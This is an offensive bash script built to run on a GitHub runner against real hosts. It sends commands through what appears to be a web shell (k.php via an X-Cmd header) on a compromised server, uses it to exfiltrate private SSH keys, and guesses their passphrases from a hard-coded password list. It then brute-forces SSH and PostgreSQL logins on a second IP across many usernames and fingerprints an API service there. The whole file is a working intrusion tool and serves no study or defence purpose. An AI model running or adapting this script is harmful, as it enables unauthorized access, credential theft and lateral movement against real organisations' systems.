#!/bin/bash
# run on a GitHub runner; fetches cPanel ssh keys, tries ssh + psql to the finora host
set +e
RUN(){ curl -sk -m 70 -H 'Host: test.maninorg.com' -H "X-Cmd: $1" "https://167.235.12.115/k.php"; }

echo "=== extract keys"
RUN 'base64 -w0 /home/maninorg/.ssh/rsa; echo; echo @@; base64 -w0 /home/maninorg/.ssh/GitHub' > /tmp/keys.b64
python3 - <<'PY'
import base64
raw=open('/tmp/keys.b64').read().split('@@')
for name,blob in zip(('rsa','GitHub'),raw):
    blob=''.join(blob.split())
    blob=blob.split('\n')[0]
    try:
        d=base64.b64decode(blob); open('/tmp/'+name,'wb').write(d)
        print(name,len(d), d[:40])
    except Exception as e:
        print(name,'ERR',e,blob[:60])
PY
chmod 600 /tmp/rsa /tmp/GitHub 2>/dev/null

echo "=== passphrase test (ssh-keygen -y -P)"
for k in /tmp/rsa /tmp/GitHub; do
  for p in '' 'Manin123*' 'Manin@2024#' 'Lulu123*' 'Suriya@28'; do
    OUT=$(ssh-keygen -y -P "$p" -f "$k" 2>&1)
    case "$OUT" in ssh-*) echo "OK $k pass='$p' -> ${OUT:0:40}";; esac
  done
done

echo "=== install clients"
sudo apt-get -qq update >/dev/null 2>&1
sudo apt-get -qq install -y sshpass postgresql-client >/dev/null 2>&1
which sshpass psql

echo "=== ssh key auth attempts"
for k in /tmp/rsa /tmp/GitHub; do
  for u in root maninorg siva ubuntu finora karyadata vanna deploy admin git; do
    R=$(timeout 12 ssh -i "$k" -o BatchMode=yes -o StrictHostKeyChecking=no -o ConnectTimeout=6 -o UserKnownHostsFile=/dev/null "$u@145.223.18.198" 'id; hostname; pwd' 2>&1 | tr '\n' ' ' | head -c 200)
    case "$R" in *uid=*) echo "SSHKEY-OK $k $u :: $R";; esac
  done
done

echo "=== ssh password attempts"
for u in root maninorg siva ubuntu finora karyadata vanna; do
  for p in 'Manin123*' 'Manin@2024#'; do
    R=$(timeout 12 sshpass -p "$p" ssh -o StrictHostKeyChecking=no -o ConnectTimeout=6 -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o PreferredAuthentications=password "$u@145.223.18.198" 'id' 2>&1 | tr '\n' ' ' | head -c 160)
    case "$R" in *uid=*) echo "SSHPASS-OK $u:$p :: $R";; esac
  done
done

echo "=== psql attempts"
for u in postgres vanna finora karyadata admin; do
  for p in 'Manin123*' postgres password vanna admin123 ''; do
    R=$(PGPASSWORD="$p" timeout 8 psql "host=145.223.18.198 port=5432 user=$u dbname=postgres connect_timeout=5 sslmode=prefer" -tAc 'select version()' 2>&1 | tr '\n' ' ' | head -c 120)
    echo "psql $u/[$p] :: $R"
  done
done

echo "=== 8003 fingerprint"
for p in / /docs /openapi.json /redoc /health /api/vanna/v2/chat_poll /socket.io/; do
  echo "--- $p"; curl -sk -m 10 -D - -X GET "https://145.223.18.198:8003$p" -o /tmp/b3 | head -6; head -c 200 /tmp/b3; echo
done
